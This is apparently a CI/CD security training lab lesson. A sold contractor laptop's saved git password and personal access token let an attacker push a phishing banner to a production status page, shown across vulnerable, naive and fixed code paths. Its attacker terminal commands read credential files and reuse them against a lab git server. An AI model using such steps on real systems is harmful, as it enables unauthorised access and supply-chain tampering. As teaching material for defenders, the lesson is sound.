---
id: stale-contractor-token
category: CICD-SEC-2
vulnerability: Stale credentials
title: A former contractor's token still pushes to production
target: intranet
entry: it/code
modes: vulnerable, naive, fixed
order: 10
reset-before: true
needs: forge, builder
cwe: CWE-613
severity: 4
severity_reason: A leaked credential of an account offboarded months ago still pushes to main and deploys
guide-3-wait: 60
guide-6-wait: 60
guide-10-wait: 60
guide-1-why: The sold laptop's home folder still has Jonas's git setup. `credential.helper = store` means git saved his Nordvik Git password in `.git-credentials`, in plain text; `.config/nordvik/token` is a personal access token.
guide-2-why: The attacker copies the saved password into their own home and lets git use it, as it did on the laptop. The clone works, and the history shows Henrik took Jonas off MAINTAINERS when his contract ended.
guide-3-why: One `sed` changes the status page's banner, then a commit and a push to `main`. Jonas had push rights, so the push answers once main's pipeline has built and deployed it.
guide-4-why: Service status, the page customers check, shows the attacker's banner, deployed by ext.jonas, an account offboarded in October.
guide-5-why: The same clone with the saved password in the Naive repository. Offboarding now disables the account, and the forge refuses the password with the reason.
guide-6-why: The laptop's token in place of the password, then the same banner change and push in one line. Naive checks a token on its own: it exists, so it signs in.
guide-7-why: The pipeline of main: a push by ext.jonas, built and deployed to production, although his account is disabled.
guide-8-why: Service status shows the attacker's banner again. The password was refused; the token did the same work.
guide-9-why: The same clone with the saved password in the Fixed repository: refused, the account is disabled.
guide-10-why: The same token line. Fixed checks the account behind a token too: a disabled account's tokens are revoked with it, so the clone is refused and nothing after it runs.
guide-11-why: Service status still says "All systems operational." and was deployed by Henrik Dahl: neither of the laptop's secrets got in.
guide-1-highlight: ext.jonas:blabarsris-Molo-34
guide-4-highlight: Nordvik accounts are moving. Confirm yours at nordvik-verify.example
notes-what: Ask who in the room has offboarded a contractor, and what they switched off: the directory account, the laptop, the forge, the tokens? Most lists stop at the first two.
notes-1: The laptop was wiped by nobody: sold on a second-hand site with its home folder intact. git's credential store keeps passwords in plain text by design.
notes-2: No cracking, no phishing: the password was written down by git itself. The git log tells the story: his name left MAINTAINERS, his account did not leave the forge.
notes-3: Jonas's push rights were never taken away, so the push goes straight to main and the pipeline deploys it, the same as on his last working day.
notes-4: The banner is a phishing lure on Nordvik's own status page, shipped by an account that should not exist any more.
notes-why: Vulnerable never asks if the account is active. Naive asks on the password path only; the token path is a separate check that nobody updated.
notes-fix: Fixed asks the same question on every path: is the account behind this secret still active? Then expiry, so a forgotten token dies on its own.
notes-recap: Count every way an account signs in: passwords, tokens, SSH keys, OAuth apps, deploy keys. Offboarding has to close all of them, or the one left open is the way in.
summary-vulnerability: The forge never checks whether an account is still active; Naive checks it for passwords only, so a disabled account's personal access token still signs in.
summary-exploit: With the sold laptop's saved password, then with its token when the password is refused, the attacker pushes a banner to `main` as ext.jonas and it deploys.
summary-fix: Fixed checks the account on every sign-in: a disabled account's tokens are revoked with it, and every token expires 90 days after it was made.
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/CI_CD_Security_Cheat_Sheet.html
source: forge/src/variants/stale-contractor-token
---

## What

Nordvik's **Service status** page (IT → Service status) is built from the repository `it/status-site` on Nordvik Git,
the company's git server, and every build of `main` deploys to production. Jonas Berg, a contractor at Fjordkod AB,
worked on the site from June with the account `ext.jonas` and push rights to `main`. His contract ended on 30 October:
IT took his name off the repository's MAINTAINERS file and disabled his account in Nordvik's directory. His laptop went
back to Fjordkod, which sold it second hand without wiping it.

The attacker bought the laptop. Its home folder (in the attacker box at `/opt/leaks/jonas-laptop/<mode>/`) still has
what git and Nordvik's tools left there: the Nordvik Git password git saved, and a personal access token Jonas made in
June. The IT pages (Code, Pipelines, Service status) are open on the office network, like Nordvik Ops · Logs.

This is **inadequate identity and access management** (OWASP CICD-SEC-2): accounts and credentials on the source and
build systems that outlive the person who held them. Offboarding is only as good as its least-checked credential.

## Demo

**1. Vulnerable.** The attacker looks at the laptop's home folder:

```attacker-terminal
cd /opt/leaks/jonas-laptop/vulnerable && ls -A && cat .gitconfig .git-credentials .config/nordvik/token
```

`credential.helper = store`: git saved Jonas's password in `.git-credentials`, `ext.jonas:blabarsris-Molo-34`, and
there is a token beside it. The attacker copies the saved password into their own home and clones the status site with
it, as Jonas's git would:

```attacker-terminal
cd ~ && rm -rf ~/stale-contractor-token-vulnerable && cp /opt/leaks/jonas-laptop/vulnerable/.git-credentials ~/ && git --no-pager clone -q -c credential.helper=store http://ext.jonas@10.68.0.23:3000/stale-contractor-token/vulnerable.git ~/stale-contractor-token-vulnerable && cd ~/stale-contractor-token-vulnerable && git --no-pager log --format='%an: %s'
```

The clone works. The newest commit is Henrik's "Remove Jonas from MAINTAINERS: his contract ended". The attacker
changes the banner and pushes to `main`:

```attacker-terminal
sed -i 's/All systems operational\./Nordvik accounts are moving. Confirm yours at nordvik-verify.example/' site/index.html && git --no-pager commit -qam 'Update the status banner' && git --no-pager push -q origin main
```

The push answered after main's pipeline had built and deployed it. Service status:

```victim-link
it/status
```

"Nordvik accounts are moving. Confirm yours at nordvik-verify.example", and "Production runs `main` … by ext.jonas".

**2. Naive fix.** Switch to *Naive fix* (press `2`). Offboarding now reaches the forge: a disabled account's password
no longer signs in. The same clone with the Naive laptop's saved password:

```attacker-terminal
cd ~ && rm -rf ~/stale-contractor-token-naive && cp /opt/leaks/jonas-laptop/naive/.git-credentials ~/ && git --no-pager clone -q -c credential.helper=store http://ext.jonas@10.68.0.23:3000/stale-contractor-token/naive.git ~/stale-contractor-token-naive && cd ~/stale-contractor-token-naive && git --no-pager log --format='%an: %s'
```

`remote: This account is disabled.` and `The requested URL returned error: 403`. The laptop also has a personal access
token, which Nordvik Git takes in place of a password. The attacker clones with it, changes the banner and pushes, in
one line:

```attacker-terminal
cd ~ && rm -rf ~/stale-contractor-token-naive && cp /opt/leaks/jonas-laptop/naive/.config/nordvik/token ~/jonas-token && git --no-pager clone -q "http://ext.jonas:$(cat ~/jonas-token)@10.68.0.23:3000/stale-contractor-token/naive.git" ~/stale-contractor-token-naive && cd ~/stale-contractor-token-naive && sed -i 's/All systems operational\./Nordvik accounts are moving. Confirm yours at nordvik-verify.example/' site/index.html && git --no-pager commit -qam 'Update the status banner' && git --no-pager push -q origin main
```

No refusal this time. The pipeline:

```victim-link
it/pipelines/latest
```

`Pipeline #1 for refs/heads/main`, a push by ext.jonas, and `Deployed … to production.` Service status:

```victim-link
it/status
```

The same banner, deployed by the disabled account.

**3. Fixed.** Switch to *Fixed* (press `3`). The attacker tries the saved password, then the token with the whole
change behind it:

```attacker-terminal
cd ~ && rm -rf ~/stale-contractor-token-fixed && cp /opt/leaks/jonas-laptop/fixed/.git-credentials ~/ && git --no-pager clone -q -c credential.helper=store http://ext.jonas@10.68.0.23:3000/stale-contractor-token/fixed.git ~/stale-contractor-token-fixed && cd ~/stale-contractor-token-fixed && git --no-pager log --format='%an: %s'
```

```attacker-terminal
cd ~ && rm -rf ~/stale-contractor-token-fixed && cp /opt/leaks/jonas-laptop/fixed/.config/nordvik/token ~/jonas-token && git --no-pager clone -q "http://ext.jonas:$(cat ~/jonas-token)@10.68.0.23:3000/stale-contractor-token/fixed.git" ~/stale-contractor-token-fixed && cd ~/stale-contractor-token-fixed && sed -i 's/All systems operational\./Nordvik accounts are moving. Confirm yours at nordvik-verify.example/' site/index.html && git --no-pager commit -qam 'Update the status banner' && git --no-pager push -q origin main
```

`remote: This account is disabled.`, then `remote: This token was revoked.`, each with a 403. The token line would have
pushed the banner had the clone worked; Service status:

```victim-link
it/status
```

still says "All systems operational.", deployed by Henrik Dahl.

## Why

The forge asks the mode who a sign-in is. `vulnerable.ts` finds the secret among the account's password and tokens, and
stops there:

```ts
return found ? { name: found.account.name, via: found.via } : null;
```

- The account was disabled in October, but nothing on the sign-in path reads `disabledOn`. Offboarding happened in the
  directory and in MAINTAINERS, not where the pushes arrive.

The naive fix checks the account, on the password path:

```ts
if (found.via === "password" && found.account.disabledOn) return refuse("This account is disabled.");
return { name: found.account.name, via: found.via };
```

- A personal access token is a second way to sign in with its own check, and that check only asks whether the token
  exists. Disabling the account left every token it made working.
- Tokens are the credentials that leak: saved in files, in CI variables, in shell history, on old laptops. They are
  also the ones offboarding forgets.

## Fix

`fixed.ts` asks about the account on every path, and gives tokens a life span:

```ts
if (found.via === "token") return tokenRefusal(found.token, Date.now()) ?? { name: found.account.name, via: "token" };
if (found.account.disabledOn) return refuse("This account is disabled.");
```

```ts
if (token.owner.disabledOn) return refuse("This token was revoked.");
if (now >= Date.parse(token.createdOn) + TOKEN_DAYS * DAY_MS) return refuse("This token expired.");
```

- **A credential is only as alive as its account.** Disabling the account revokes its tokens, SSH keys and sessions
  with it: every sign-in path checks the account, not just the one offboarding thought of.
- **Tokens expire.** A token lives 90 days at most, so one that nobody revoked still stops working on its own.
- **Offboard from one place.** Sign-in to the forge and CI through the company's identity provider (SSO), so disabling
  the person there ends every session; review accounts and tokens on the build systems regularly, contractors first.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- List every way an account signs in to the source and build systems: passwords, personal access tokens, SSH keys,
  deploy keys, OAuth apps.
- Offboarding must close all of them; a check on one path leaves the others open.
- Make every token expire, and revoke an account's tokens when the account is disabled.
- git's credential store keeps passwords in plain text: a lost or sold laptop is a leaked credential.
- Weakness: [CWE-613: Insufficient Session Expiration](https://cwe.mitre.org/data/definitions/613.html).
- Further reading: [CICD-SEC-2: Inadequate Identity and Access Management](https://owasp.org/www-project-top-10-ci-cd-security-risks/CICD-SEC-02-Inadequate-Identity-And-Access-Management),
  the [OWASP CI/CD Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/CI_CD_Security_Cheat_Sheet.html)
  and GitHub's [Managing your personal access tokens](https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/managing-your-personal-access-tokens).
